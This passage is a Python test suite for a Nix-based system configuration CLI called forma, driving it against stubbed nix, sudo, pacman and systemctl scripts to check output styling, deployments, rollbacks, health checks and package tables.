# pyright: standard
"""Run the built forma command against fake nix, sudo and Home Manager state."""

import datetime
import errno
import http.server
import json
import os
import pty
import pwd
import re
import select
import shutil
import signal
import subprocess
import sys
import tempfile
import termios
import threading
import time
import tomllib
import unittest
from pathlib import Path
from unittest import mock

from host_engine import write_executable
from testing import running

INPUTS = json.loads(os.environ["TEST_INPUTS"])
PACKAGE_SOURCE = Path(INPUTS["package"])
FORMA = INPUTS["forma"]
NIX = shutil.which("nix") or ""
# The question of the AUR review.
QUESTION = "[a]ccept"
# The locked commit of most flag cases: one verified source.
FLAG_BASE = {
    "version": "1.0-1",
    "extra": "\tsource = https://example.org/x-1.tar.gz\n\tsha256sums = 0123\n",
}
# Takes colors, once the environment of a test drops NO_COLOR.
TERMINAL = "xterm-256color"
SGR = re.compile(r"\033\[([0-9;]*)m")
# The running row of host-engine: it hides the cursor, and at its end it shows
# the cursor and erases its line.
ROW = re.compile(r"\033\[\?25l.*?\033\[\?25h\r\033\[1A\033\[2K", re.DOTALL)
if not NIX:
    raise RuntimeError("nix is required for installer fixtures")


def without_styles(output: str) -> str:
    return SGR.sub("", output)


def style_at(output: str, text: str) -> str:
    """The style of the first `text` in `output` without its codes, "" for none.

    A text with more than one style is an error.
    """
    styles: list[str] = []
    plain = style = ""
    end = 0
    for code in SGR.finditer(output):
        part = output[end : code.start()]
        plain += part
        styles += [style] * len(part)
        style = "" if code[1] in ("", "0") else code[1]
        end = code.end()

    plain += output[end:]
    styles += [style] * (len(plain) - len(styles))
    start = plain.index(text)
    found = set(styles[start : start + len(text)])
    if len(found) != 1:
        raise AssertionError(f"{text!r} has the styles {sorted(found)}")

    return found.pop()


def last_code_resets(output: str) -> bool:
    codes = SGR.findall(output)
    return not codes or codes[-1] in ("", "0")


def table_cells(stdout: str) -> list[list[str]]:
    """The cells of the first table: columns are two or more spaces apart."""
    return [
        re.split(r"\s{2,}", line.strip())
        for line in stdout.split("\n\n")[0].splitlines()[1:]
    ]


def days_ago(days):
    return datetime.datetime.now(datetime.UTC).date() - datetime.timedelta(days=days)


class Archive(http.server.BaseHTTPRequestHandler):
    """The package archive: each day but `absent`, or `status` alone."""

    absent: frozenset[datetime.date] = frozenset()
    status = 200

    def do_HEAD(self):
        missing = self.path in {
            f"/{day:%Y/%m/%d}/core/os/x86_64/core.db" for day in self.absent
        }
        self.send_response(404 if missing else self.status)
        self.end_headers()

    def log_message(self, format, *args):
        pass


class FormaTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Archive)
        cls.addClassCleanup(server.server_close)
        cls.addClassCleanup(server.shutdown)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        cls.archive = f"http://127.0.0.1:{server.server_port}"

    def setUp(self):
        self.root = Path(self.enterContext(tempfile.TemporaryDirectory()))
        self.home = self.root / "home"
        self.flake = self.home / ".config/forma"
        self.flake.mkdir(parents=True)
        (self.flake / "flake.nix").write_text("{}")
        self.calls = self.root / "calls"
        bin_dir = self.root / "bin"
        bin_dir.mkdir()
        artifact = self.root / "artifact/bin"
        artifact.mkdir(parents=True)
        self.script(
            artifact / "fixture-deployment",
            f'echo "deploy $*" >> {self.calls}\n'
            '[[ $# -ne 0 || -z ${SWITCH_STATUS:-} ]] || exit "$SWITCH_STATUS"\n'
            'exit "${DEPLOY_STATUS:-0}"',
        )
        self.script(
            bin_dir / "nix",
            f'echo "nix $*" >> {self.calls}\n'
            # FAKE_EVAL_FAILS limits the failure to the evaluations that name it.
            'if [[ " $* " == *" eval "* && -n ${FAKE_EVAL_ERROR:-} '
            '&& "$*" == *"${FAKE_EVAL_FAILS:-}"* ]]; then\n'
            '  echo "$FAKE_EVAL_ERROR" >&2; exit 1\n'
            "fi\n"
            # The one evaluation of checkhealth.
            'if [[ " $* " == *" eval "*lib.checkhealth* ]]; then\n'
            "  separator={\n"
            # value NAME FILE DEFAULT: the field, when the expression asks for it.
            '  value() { [[ $all == *"c.$1"* ]] || return 0; '
            'echo "$separator\\"$1\\": $([[ -n $2 ]] && cat "$2" || echo "$3")"; '
            "separator=,; }\n"
            '  all=$*; value manifest "${FAKE_EVAL:-}" "[]"\n'
            '  value patched "${FAKE_PATCHED:-}" "[]"\n'
            '  value mirrors "${FAKE_MIRRORS:-}" "[]"\n'
            '  value noctalia "" "${FAKE_NOCTALIA:-null}"; echo "}"; exit 0\n'
            "fi\n"
            # A machine without AUR packages, unless a test declares some.
            'if [[ " $* " == *"lib.packageManifest"* && -z ${FAKE_EVAL:-} ]]; then\n'
            '  echo "[]"; exit 0\n'
            "fi\n"
            'if [[ " $* " == *" eval "* && -n ${FORMA_TEST_STORE:-} ]]; then\n'
            f'  exec {NIX} --store "$FORMA_TEST_STORE" "$@"\n'
            "fi\n"
            'if [[ -n ${FORMA_TEST_TRACKED:-} && " $* " == *" build "* ]]; then\n'
            '  git -C "$FORMA_TEST_TRACKED" ls-files --error-unmatch -- runners/frontend.toml '
            "runners/base.toml runners/ca/public.crt > /dev/null || exit 91\n"
            "fi\n"
            'if [[ " $* " == *" flake update "* ]]; then\n'
            "  prev=; for a; do [[ $prev == --flake ]] && dir=$a; prev=$a; done\n"
            '  [[ -z ${FAKE_LOCK:-} ]] || cp "$FAKE_LOCK" "$dir/flake.lock"\n'
            '  exit "${FAKE_UPDATE_STATUS:-0}"\n'
            "fi\n"
            'if [[ " $* " == *" eval "* && -n ${FAKE_EVAL:-} ]]; then\n'
            '  cat "$FAKE_EVAL"; exit 0\n'
            "fi\n"
            'if [[ " $* " == *" run "* ]]; then\n'
            "  prev=; for a; do [[ $prev == --switch-report ]] && report=$a; prev=$a; done\n"
            '  [[ -z ${FAKE_REPORT:-} || -z ${report:-} ]] || echo "$FAKE_REPORT" > "$report"\n'
            "  [[ -z ${FAKE_INTERRUPT:-} ]] || kill -INT 0\n"
            "fi\n"
            '[[ -z ${NIX_STATUS:-} ]] || exit "$NIX_STATUS"\n'
            f'[[ " $* " != *" --print-out-paths "* ]] || echo {self.root / "artifact"}',
        )
        self.script(bin_dir / "sudo", f'echo "sudo $*" >> {self.calls}')
        self.env = {
            "HOME": str(self.home),
            "PATH": f"{bin_dir}:{os.environ['PATH']}",
            "NO_COLOR": "1",
            "FORMA_TEST_ARCHIVE": self.archive,
            "FAKE_NOCTALIA": '{"enabled": true}',
        }

    def script(self, path, body):
        write_executable(path, f"#!{shutil.which('bash')}\n{body}\n")

    def run_forma(self, *args, timeout=None, **env):
        return subprocess.run(
            [FORMA, *args],
            env=self.env | env,
            capture_output=True,
            text=True,
            timeout=timeout,
        )

    def recorded(self):
        return self.calls.read_text().splitlines() if self.calls.exists() else []

    def run_forma_tty(self, *args, size=(0, 0), **env):
        """Run forma on a terminal of `size` rows and columns; return its exit
        status and its output."""
        master, slave = pty.openpty()
        termios.tcsetwinsize(slave, size)
        process = subprocess.Popen(
            [FORMA, *args],
            env=(self.env | env),
            stdin=subprocess.DEVNULL,
            stdout=slave,
            stderr=slave,
        )
        os.close(slave)

        return self.read_terminal(process, master)

    def run_forma_half_tty(self, piped, *args):
        """Run forma with the stream `piped` in a pipe and the other on a
        terminal; return the text of the pipe and of the terminal."""
        master, slave = pty.openpty()
        process = subprocess.Popen(
            [FORMA, *args],
            env=self.env,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE if piped == "stdout" else slave,
            stderr=subprocess.PIPE if piped == "stderr" else slave,
            text=True,
        )
        os.close(slave)
        with getattr(process, piped) as pipe:
            _, terminal = self.read_terminal(process, master)

            return pipe.read(), terminal

    def read_terminal(self, process, master):
        """The exit status and the output of `process`, read while it runs: a
        terminal holds less than one long output. Closes `master`."""
        output = bytearray()
        deadline = time.monotonic() + 10
        try:
            while True:
                left = max(0, deadline - time.monotonic())
                if not select.select([master], [], [], left)[0]:
                    raise TimeoutError(output.decode(errors="replace"))

                try:
                    chunk = os.read(master, 65536)
                except OSError as error:
                    if error.errno != errno.EIO:
                        raise

                    break

                if not chunk:
                    break

                output.extend(chunk)

            status = process.wait(timeout=10)
        finally:
            if process.poll() is None:
                process.kill()
                process.wait()

            os.close(master)

        return status, output.decode().replace("\r\n", "\n")

    def assert_styled(self, output, expected):
        """`output` holds a style, closes each before its newline, and is
        `expected` without them."""
        self.assertRegex(output, SGR)
        self.assertEqual(without_styles(output), expected)
        self.assertNotIn("\033", expected)
        for line in output.splitlines():
            self.assertTrue(last_code_resets(line), repr(line))

    def test_cached_build_reports_artifact_only_after_success(self):
        result = self.run_forma("build")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(str(self.root / "artifact"), result.stdout)
        failed = self.run_forma("build", NIX_STATUS="7")
        self.assertEqual(failed.returncode, 7)
        self.assertEqual(failed.stdout, "")
        self.assertFalse(any(call.startswith("deploy") for call in self.recorded()))

    def color_terminal(self):
        self.env.pop("NO_COLOR", None)
        self.env["TERM"] = TERMINAL

    def test_native_output_colors_follow_terminal_policy(self):
        self.color_terminal()
        self.env |= self.packages_fixture() | {"FORMA_ROOT": str(self.root)}
        self.script(self.root / "bin/systemctl", "exit 1")
        self.system_generations("nix-config-system")
        log = self.root / "var/log/pacman.log"
        log.parent.mkdir(parents=True)
        log.write_text(
            "[2026-01-02T00:00:00+0000] [ALPM] upgraded kitty (0.48.2-1 -> 0.49.2-1)\n"
        )
        # The refusal of this checkout names its path, which holds a command.
        named = self.root / "forma switch"
        named.mkdir()
        (named / "flake.nix").write_text("{}")
        outputs = {}
        rows = {}
        for command, args in (
            ("version", ("--version",)),
            ("help", ("--help",)),
            ("status", ("status",)),
            ("checkhealth", ("checkhealth",)),
            ("packages", ("packages",)),
            ("changes", ("changes", "--since", "2026-01-01")),
            ("generations", ("generations",)),
            ("build", ("build",)),
            ("no checkout", ("--dir", str(self.root), "build")),
            ("refusal", ("--dir", str(named), "upgrade", "self")),
        ):
            with self.subTest(args=args):
                plain = self.run_forma(*args)
                expected = plain.stdout + plain.stderr
                code, colored = self.run_forma_tty(*args)
                rows[command] = without_styles("".join(ROW.findall(colored)))
                colored = ROW.sub("", colored)
                outputs[command] = colored
                self.assertEqual(code, plain.returncode)
                self.assert_styled(colored, expected)
                for disabled in ({"NO_COLOR": ""}, {"TERM": "dumb"}, {"CI": "1"}):
                    code, output = self.run_forma_tty(*args, **disabled)
                    self.assertEqual(code, plain.returncode)
                    self.assertEqual(output, expected)

        with self.subTest("a row names each running check"):
            for line in outputs["checkhealth"].splitlines():
                label = without_styles(line).split()[1]
                self.assertRegex(rows["checkhealth"], rf"\S {label} ")

        with self.subTest("health states differ"):
            health = outputs["checkhealth"]
            self.assertNotEqual(style_at(health, "warn"), style_at(health, "ok"))

        with self.subTest("a hint is one style"):
            self.assertTrue(style_at(outputs["checkhealth"], "forma upgrade aur"))

        with self.subTest("the active generation differs"):
            listing = outputs["generations"]
            self.assertNotEqual(
                style_at(listing, "*    7"), style_at(listing, "     5")
            )

        with self.subTest("a package state has its own style"):
            for state in ("missing", "pending"):
                self.assertTrue(style_at(outputs["packages"], state))

        with self.subTest("versions differ"):
            changes = outputs["changes"]
            self.assertNotEqual(
                style_at(changes, "0.48.2-1"), style_at(changes, "0.49.2-1")
            )

        for command, message in (
            ("no checkout", "no checkout found"),
            ("refusal", f"{named}/flake.nix must set the forma input URL"),
        ):
            with self.subTest("an error is plain after its prefix", command=command):
                error = outputs[command]
                self.assertTrue(style_at(error, "forma:"))
                self.assertEqual(style_at(error, message), "")

    def test_each_stream_follows_its_own_terminal(self):
        self.color_terminal()
        self.env["FORMA_ROOT"] = str(self.root)
        refused = ("--dir", str(self.root), "build")
        piped, _ = self.run_forma_half_tty("stdout", "status")
        self.assertIn("Checkout", piped)
        self.assertNotIn("\033", piped)
        _, terminal = self.run_forma_half_tty("stdout", *refused)
        self.assertTrue(style_at(terminal, "forma:"))
        piped, _ = self.run_forma_half_tty("stderr", *refused)
        self.assertIn("forma: no checkout found", piped)
        self.assertNotIn("\033", piped)

    def test_entrypoint_never_writes_bytecode_beside_its_package(self):
        package = self.root / "forma"
        shutil.copytree(PACKAGE_SOURCE, package)
        package.chmod(0o755)
        cli = package / "cli.py"
        cli.chmod(0o644)
        cli.write_text(cli.read_text().replace("@version@", "fixture-bytecode-check"))
        # Nix Python loads .pth files from NIX_PYTHONPATH even with -I. Put a
        # writable package first, so store permissions cannot hide a write.
        (self.root / "first.pth").write_text(
            f"import sys; sys.path.insert(0, {str(self.root)!r})\n"
        )
        result = self.run_forma("--version", NIX_PYTHONPATH=str(self.root))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("forma fixture-bytecode-check", result.stdout)
        self.assertEqual(list(package.rglob("*.pyc")), [])

    def test_checkout_resolution(self):
        other = self.root / "other"
        other.mkdir()
        (other / "flake.nix").write_text("{}")
        self.run_forma("build")
        self.assertIn(f"{self.flake}#deployment", self.recorded()[-1])
        self.run_forma("build", FORMA_DIR=str(other))
        self.assertIn(f"{other}#deployment", self.recorded()[-1])
        self.run_forma("build", FORMA_DIR="")
        self.assertIn(f"{self.flake}#deployment", self.recorded()[-1])
        result = self.run_forma("--dir", str(self.root), "build")
        self.assertEqual(result.returncode, 2)
        self.assertIn("no checkout found", result.stderr)

    def test_deployment_modes_and_recorded_switches(self):
        state = self.home / ".local/state/forma/last-switch"
        for command, expected in (
            ("plan", "deploy --plan"),
            ("uninstall", "deploy --uninstall"),
            ("switch", "deploy"),
        ):
            with self.subTest(command):
                state.unlink(missing_ok=True)
                result = self.run_forma(command)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(self.recorded()[-1].rstrip(), expected)
                self.assertEqual(state.exists(), command == "switch")

        state.unlink()
        result = self.run_forma("forget", "file:hosts")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.recorded()[-1].rstrip(), "deploy --forget file:hosts")
        self.assertFalse(state.exists())
        for args in (["forget"], ["forget", "a", "b"]):
            with self.subTest(args):
                self.assertEqual(self.run_forma(*args).returncode, 2)

        result = self.run_forma("--verbose", "upgrade", "system", DEPLOY_STATUS="3")
        # checkhealth reports after an update; the update's status stays the result.
        self.assertEqual(result.returncode, 3)
        self.assertRegex(result.stdout, r"(?m)^(ok|warn) +pending ")
        deployments = [call for call in self.recorded() if call.startswith("deploy")]
        self.assertEqual(deployments[-1], "deploy --update --verbose")
        self.assertFalse(state.exists())

    def test_input_overrides_reach_every_nix_call(self):
        override = ("--override-input", "forma", "path:/src/forma")
        self.assertEqual(self.run_forma(*override, "switch").returncode, 0)
        self.assertEqual(self.run_forma(*override, "check").returncode, 0)
        nix_calls = [call for call in self.recorded() if call.startswith("nix ")]
        self.assertEqual(len(nix_calls), 2)
        for call in nix_calls:
            self.assertIn(" ".join(override), call)

        self.assertEqual(self.run_forma("--override-input", "forma").returncode, 2)

    def test_noctalia_uses_the_checkout_and_input_overrides(self):
        override = ("--override-input", "forma", "path:/src/forma")
        self.assertEqual(self.run_forma(*override, "noctalia", "deploy").returncode, 0)
        tail = self.recorded()[-1].split(" -- ", 1)[1]
        self.assertEqual(tail, f"deploy --repo {self.flake} {' '.join(override)}")
        self.run_forma(*override, "noctalia", "capture", "--repo", "/elsewhere")
        tail = self.recorded()[-1].split(" -- ", 1)[1]
        self.assertEqual(
            tail, "capture --repo /elsewhere --override-input forma path:/src/forma"
        )

    def test_noctalia_deploy_on_nixos_records_the_switch(self):
        (self.root / "etc").mkdir(exist_ok=True)
        (self.root / "etc/NIXOS").write_text("")
        self.env["FORMA_ROOT"] = str(self.root)
        state = self.home / ".local/state/forma/last-switch"
        deployment = "/nix/store/0000-fixture-deployment"
        # A switch whose verification failed: the record and the tool's status.
        result = self.run_forma(
            "noctalia", "deploy", FAKE_REPORT=deployment, NIX_STATUS="1"
        )
        self.assertEqual(result.returncode, 1)
        self.assertEqual(state.read_text().split()[1:], ["unknown", deployment])
        # No switch: the record stays.
        state.write_text("earlier\n")
        result = self.run_forma("noctalia", "deploy", "--dry-run")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(state.read_text(), "earlier\n")
        # An interrupt after the switch: forma still records it; the tool dies
        # by SIGINT, which shows that it kept the default action.
        interrupted = subprocess.run(
            [FORMA, "noctalia", "deploy"],
            env=self.env | {"FAKE_REPORT": deployment, "FAKE_INTERRUPT": "1"},
            capture_output=True,
            text=True,
            start_new_session=True,
        )
        self.assertEqual(interrupted.returncode, 130, interrupted.stderr)
        self.assertEqual(state.read_text().split()[2], deployment)
        # The record names the checkout that the tool built.
        other = self.root / "other"
        other.mkdir()
        git = ["git", "-C", str(other), "-c", "user.name=t", "-c", "user.email=t@t"]
        subprocess.run([*git, "init", "-q"], check=True)
        subprocess.run(
            [*git, "commit", "-q", "--allow-empty", "-m", "init"], check=True
        )
        head = subprocess.run(
            [*git, "rev-parse", "--short", "HEAD"],
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()
        result = self.run_forma(
            "noctalia", "deploy", "--repo", str(other), FAKE_REPORT=deployment
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(state.read_text().split()[1], head)

    def test_failed_build_never_deploys(self):
        result = self.run_forma("switch", NIX_STATUS="1")
        self.assertNotEqual(result.returncode, 0)
        self.assertFalse(any(call.startswith("deploy") for call in self.recorded()))

    def test_upgrade_system_moves_the_locked_date_to_yesterday(self):
        configuration = self.flake / "configuration.nix"
        for before in ("2020-01-01", "2999-01-01"):
            with self.subTest(before=before):
                configuration.write_text(f'{{\n  arch.snapshot = "{before}";\n}}\n')
                # The day can change during the command.
                dates = {days_ago(1).isoformat()}
                result = self.run_forma("upgrade", "system", FORMA_ROOT=str(self.root))
                dates.add(days_ago(1).isoformat())
                self.assertEqual(result.returncode, 0, result.stderr)
                [locked] = re.findall(
                    r'arch\.snapshot = "(.*)";', configuration.read_text()
                )
                self.assertIn(locked, {before} if before > max(dates) else dates)
                self.assertIn("deploy --update", self.recorded())

    def test_upgrade_system_takes_the_newest_day_that_the_archive_holds(self):
        configuration = self.flake / "configuration.nix"
        before = '{\n  arch.snapshot = "2020-01-01";\n}\n'
        # The day can change during the command, so today is absent too.
        for absent, status, code in ((2, 200, 0), (9, 200, 2), (0, 503, 2)):
            with (
                self.subTest(absent=absent, status=status),
                mock.patch.object(Archive, "status", status),
                mock.patch.object(
                    Archive, "absent", {days_ago(age) for age in range(absent + 1)}
                ),
            ):
                self.calls.unlink(missing_ok=True)
                configuration.write_text(before)
                newest = days_ago(absent + 1).isoformat()
                result = self.run_forma("upgrade", "system", FORMA_ROOT=str(self.root))
                self.assertEqual(result.returncode, code, result.stderr)
                if code == 0:
                    self.assertIn(f"its newest day is {newest}", result.stderr)
                    self.assertIn(newest, configuration.read_text())
                    self.assertIn("deploy --update", self.recorded())
                else:
                    self.assertEqual(configuration.read_text(), before)
                    self.assertNotIn("deploy --update", self.recorded())

    def test_iso_bootstrap_keeps_the_date_of_its_base_installation(self):
        configuration = self.flake / "configuration.nix"
        configuration.write_text('{\n  arch.snapshot = "2020-01-01";\n}\n')
        result = self.run_forma(
            "upgrade", "system", FORMA_ROOT=str(self.root), FORMA_KEEP_SNAPSHOT="1"
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn('arch.snapshot = "2020-01-01";', configuration.read_text())
        self.assertIn("deploy --update", self.recorded())

    def system_generations(self, profile):
        """System generations 3, 5 and 7 of `profile`; 7 is current."""
        profiles = self.root / "nix/var/nix/profiles"
        profiles.mkdir(parents=True, exist_ok=True)
        for number in (3, 5, 7):
            generation = self.root / f"system-{number}"
            (generation / "bin").mkdir(parents=True)
            self.script(
                generation / "bin/fixture-deployment",
                f'echo "deployment {number} $*" >> {self.calls}',
            )
            (profiles / f"{profile}-{number}-link").symlink_to(generation)

        (profiles / profile).symlink_to(f"{profile}-7-link")

        return profiles / profile

    def test_rollback_runs_an_earlier_arch_deployment(self):
        env = {"FORMA_ROOT": str(self.root)}
        current = self.system_generations("nix-config-system")
        listing = self.run_forma("generations", **env)
        self.assertEqual(listing.returncode, 0, listing.stderr)
        self.assertEqual(
            [line.split()[:2] for line in listing.stdout.splitlines()][-1], ["*", "7"]
        )
        self.assertEqual(self.run_forma("rollback", **env).returncode, 0)
        self.assertEqual(self.recorded(), ["deployment 5 --update"])
        self.run_forma("rollback", "3", **env)
        self.assertEqual(self.recorded()[-1], "deployment 3 --update")
        current.unlink()
        current.symlink_to("nix-config-system-3-link")
        result = self.run_forma("rollback", **env)
        self.assertEqual(result.returncode, 1)
        self.assertIn("no system generation", result.stderr)

    def test_changes_lists_package_events_since_the_last_update(self):
        log = self.root / "var/log/pacman.log"
        log.parent.mkdir(parents=True)
        env = {"FORMA_ROOT": str(self.root)}
        result = self.run_forma("changes", **env)
        self.assertEqual(result.returncode, 2)
        self.assertIn("--since", result.stderr)

        def at(minutes):
            when = datetime.datetime.now().astimezone()
            return (when + datetime.timedelta(minutes=minutes)).strftime(
                "%Y-%m-%dT%H:%M:%S%z"
            )

        log.write_text(
            f"[{at(-60)}] [ALPM] upgraded before (1-1 -> 1-2)\n"
            f"[{at(-60)}] [PACMAN] Running 'pacman -Syu'\n"
        )
        self.run_forma("upgrade", "system", DEPLOY_STATUS="75", **env)
        with log.open("a") as stream:
            stream.write(
                f"[{at(1)}] [ALPM] upgraded kitty (0.48.2-1 -> 0.49.2-1)\n"
                f"[{at(1)}] [ALPM] installed claude-code (2.1-1)\n"
                f"[{at(1)}] [ALPM] removed kvantum (1.1-1)\n"
                f"[{at(1)}] [ALPM] upgraded hyprland (0.56.2-3 -> 0.56.2-4)\n"
            )

        result = self.run_forma("changes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("before", result.stdout)
        lines = [line.split() for line in result.stdout.splitlines()]
        self.assertEqual(
            lines[2:],
            [
                ["Upgraded", "(2)"],
                ["hyprland", "0.56.2-3", "->", "0.56.2-4"],
                ["kitty", "0.48.2-1", "->", "0.49.2-1"],
                [],
                ["Installed", "(1)"],
                ["claude-code", "2.1-1"],
                [],
                ["Removed", "(1)"],
                ["kvantum", "1.1-1"],
            ],
        )
        result = self.run_forma("changes", "--since", at(-90)[:10], **env)
        self.assertIn("before", result.stdout)

    def test_doctor_reports_what_needs_attention(self):
        (self.root / "manifest.json").write_text("[]")
        env = {
            "FORMA_ROOT": str(self.root),
            "FAKE_EVAL": str(self.root / "manifest.json"),
        }
        bin_dir = self.root / "bin"
        self.script(bin_dir / "uname", 'echo "${KERNEL:-7.2.11-arch1-1}"')
        (self.root / "usr/lib/modules/7.2.11-arch1-1").mkdir(parents=True)
        self.script(
            bin_dir / "systemctl",
            'case "$*" in\n'
            '  "--failed --output=json") echo "${FAILED:-[]}" ;;\n'
            '  "--user --failed --output=json") echo "[]" ;;\n'
            '  "--user is-active graphical-session.target") echo active ;;\n'
            '  "--user show "*)\n'
            '    printf "Id=watch.path\\nActiveState=%s\\nInactiveExitTimestampMonotonic=%s\\n" \\\n'
            '      "${WATCH_STATE:-active}" "${WATCH_STARTED:-5}" ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        wants = self.home / ".config/systemd/user/graphical-session.target.wants"
        wants.mkdir(parents=True)
        (wants / "watch.path").symlink_to("/nix/store/fixture-home-files/watch.path")
        files = self.root / "generation-1/home-files/.config/kitty"
        files.mkdir(parents=True)
        (files / "kitty.conf").write_text("")
        # A development link: the store link points to a local path.
        source = self.home / "src/p10k.zsh"
        source.parent.mkdir(parents=True)
        source.write_text("")
        (self.root / "store").mkdir()
        (self.root / "store/hm_p10k.zsh").symlink_to(source)
        (self.root / "generation-1/home-files/.p10k.zsh").symlink_to(
            self.root / "store/hm_p10k.zsh"
        )
        profiles = self.home / ".local/state/nix/profiles"
        profiles.mkdir(parents=True)
        (profiles / "home-manager-1-link").symlink_to(self.root / "generation-1")
        (profiles / "home-manager").symlink_to("home-manager-1-link")
        self.run_forma("switch", **env)

        result = self.run_forma("checkhealth", **env)
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertTrue(
            all(line.startswith("ok") for line in result.stdout.splitlines())
        )

        snapshot = self.flake / "homes" / pwd.getpwuid(os.getuid()).pw_name
        (snapshot / "noctalia").mkdir(parents=True)
        (snapshot / "noctalia/config.toml").write_text("")
        self.script(
            bin_dir / "noctalia-config",
            'echo "Uncaptured Noctalia changes in: bar; run forma noctalia capture"\n'
            "exit 3",
        )
        (snapshot / "noctalia/config.toml").unlink()
        baseline_only = self.run_forma("checkhealth", **env)
        self.assertIn("Uncaptured Noctalia changes in: bar", baseline_only.stdout)

        pending = self.root / "var/lib/nix-config/arch"
        pending.mkdir(parents=True)
        (pending / "hotspot.pending").write_text("")
        (self.home / ".config/kitty").mkdir(parents=True)
        (self.home / ".config/kitty/kitty.conf.bak").write_text("")
        source.unlink()
        result = self.run_forma(
            "checkhealth",
            KERNEL="7.2.6-arch2-1",
            FAILED='[{"unit": "broken.service", "active": "failed"}]',
            WATCH_STATE="inactive",
            WATCH_STARTED="0",
            **env,
        )
        self.assertEqual(result.returncode, 1)
        warnings = {
            line.split()[1]: line
            for line in result.stdout.splitlines()
            if line.startswith("warn")
        }
        self.assertEqual(
            sorted(warnings),
            [
                "develop",
                "failed",
                "kernel",
                "leftover",
                "noctalia",
                "pending",
                "started",
            ],
        )
        self.assertIn(f"~/.p10k.zsh -> {source}", warnings["develop"])
        self.assertIn("Uncaptured Noctalia changes in: bar", warnings["noctalia"])
        self.assertIn("hotspot", warnings["pending"])
        self.assertIn("7.2.6-arch2-1", warnings["kernel"])
        self.assertIn("broken.service", warnings["failed"])
        self.assertIn("watch.path", warnings["started"])
        self.assertIn("~/.config/kitty/kitty.conf.bak", warnings["leftover"])

    def packages_fixture(self):
        """A package manifest, pacman state and an active home generation."""
        user = pwd.getpwuid(os.getuid()).pw_name

        def row(name, native, manager, owner, kind, homes=()):
            return {
                "name": name,
                "native": native,
                "manager": manager,
                "owner": owner,
                "kind": kind,
                "hold": kind == "hold-only",
                "homes": list(homes),
            }

        manifest = [
            row("ripgrep", "ripgrep", "pacman", "machine", "machine"),
            row("zsh", "zsh", "pacman", "base", "required"),
            row("zen-browser", "zen-browser-bin", "aur", "desktop", "default"),
            row("sunshine", "sunshine", "lizardbyte", "sunshine", "required"),
            row("linux", "linux", "pacman", "machine", "hold-only"),
            row("onlyoffice", "onlyoffice-bin", "aur", "machine", "machine"),
            row("fixture-app", "fixture-app", "pacman", "machine", "machine"),
            row("gh", "github-cli", "home-manager", "profile-dev", "default", [user]),
            row("bat", "bat", "home-manager", "profile-base", "default", [user]),
            row("jq", "jq", "home-manager", "profile-base", "default", [user]),
            row("yq", "yq", "home-manager", "machine", "machine", ["someone-else"]),
            row("forma", None, "home-manager", "forma", "required", [user]),
            # A home's own gh and jq: a name with two rows.
            row("gh", None, "home-manager", "home-manager", "home", [user]),
            row("jq", None, "home-manager", "home-manager", "home", [user]),
        ]
        (self.root / "manifest.json").write_text(json.dumps(manifest))
        pacman = self.root / "pacman"
        pacman.mkdir()
        # -Qqe: explicit; -Qqm: foreign; -Qq: all installed.
        explicit = [
            "zsh",
            "linux",
            "sunshine",
            "onlyoffice-bin",
            "fixture-app",
            "github-cli",
            "jq",
            "vim",
        ]
        (pacman / "e").write_text("\n".join(explicit) + "\n")
        (pacman / "m").write_text("fixture-app\nzen-browser-bin\n")
        (pacman / "all").write_text("\n".join([*explicit, "bat"]) + "\n")
        self.script(
            self.root / "bin/pacman",
            # pacman translates its labels unless LC_ALL=C.
            '[ "$LC_ALL" = C ] && label="Required By" || label="被需要"\n'
            f'case "$*" in\n'
            f"  -Qqe) cat {pacman / 'e'} ;;\n"
            f"  -Qqm) cat {pacman / 'm'} ;;\n"
            f"  -Qq) cat {pacman / 'all'} ;;\n"
            '  "-Qi onlyoffice-bin") echo "$label     : fixture-suite  fixture-viewer" ;;\n'
            '  "-Qi "*) echo "$label     : None" ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        generation = self.root / "generation-3"
        generation.mkdir()
        (generation / "nix-config-packages.json").write_text(
            json.dumps(["bat", "gh", "forma"])
        )
        # The home's own jq leaves the declared jq pending.
        (generation / "nix-config-home-packages.json").write_text(
            json.dumps(["gh", "jq"])
        )
        profiles = self.home / ".local/state/nix/profiles"
        profiles.mkdir(parents=True)
        (profiles / "home-manager-3-link").symlink_to(generation)
        (profiles / "home-manager").symlink_to("home-manager-3-link")

        return {"FAKE_EVAL": str(self.root / "manifest.json")}

    def test_packages_lists_each_package_with_its_manager_and_state(self):
        result = self.run_forma("packages", **self.packages_fixture())
        self.assertEqual(result.returncode, 0, result.stderr)
        cells = table_cells(result.stdout)
        rows = {cell[0]: cell for cell in cells if cell[4] != "home"}
        home = {cell[0]: cell for cell in cells if cell[4] == "home"}
        self.assertEqual(home["jq"][-1], "in this home")
        self.assertEqual(
            rows["ripgrep"],
            ["ripgrep", "ripgrep", "pacman", "machine", "machine", "missing"],
        )
        self.assertEqual(rows["zsh"][-1], "installed")
        self.assertEqual(rows["zen-browser"][1:3], ["zen-browser-bin", "AUR"])
        self.assertEqual(rows["sunshine"][2], "LizardByte")
        self.assertEqual(rows["linux"][-2:], ["hold-only", "installed"])
        self.assertEqual(
            rows["gh"],
            [
                "gh",
                "github-cli",
                "Home Manager",
                "profile-dev",
                "default",
                "in this home",
            ],
        )
        self.assertEqual(rows["jq"][-1], "pending")
        self.assertEqual(rows["yq"][-1], "not in this home")
        self.assertEqual(rows["forma"][1:5], ["-", "Home Manager", "forma", "required"])
        self.assertEqual(len(rows), 12)

    def test_packages_reports_unmanaged_and_duplicate_packages(self):
        result = self.run_forma("packages", **self.packages_fixture())
        self.assertEqual(result.returncode, 0, result.stderr)
        sections = {
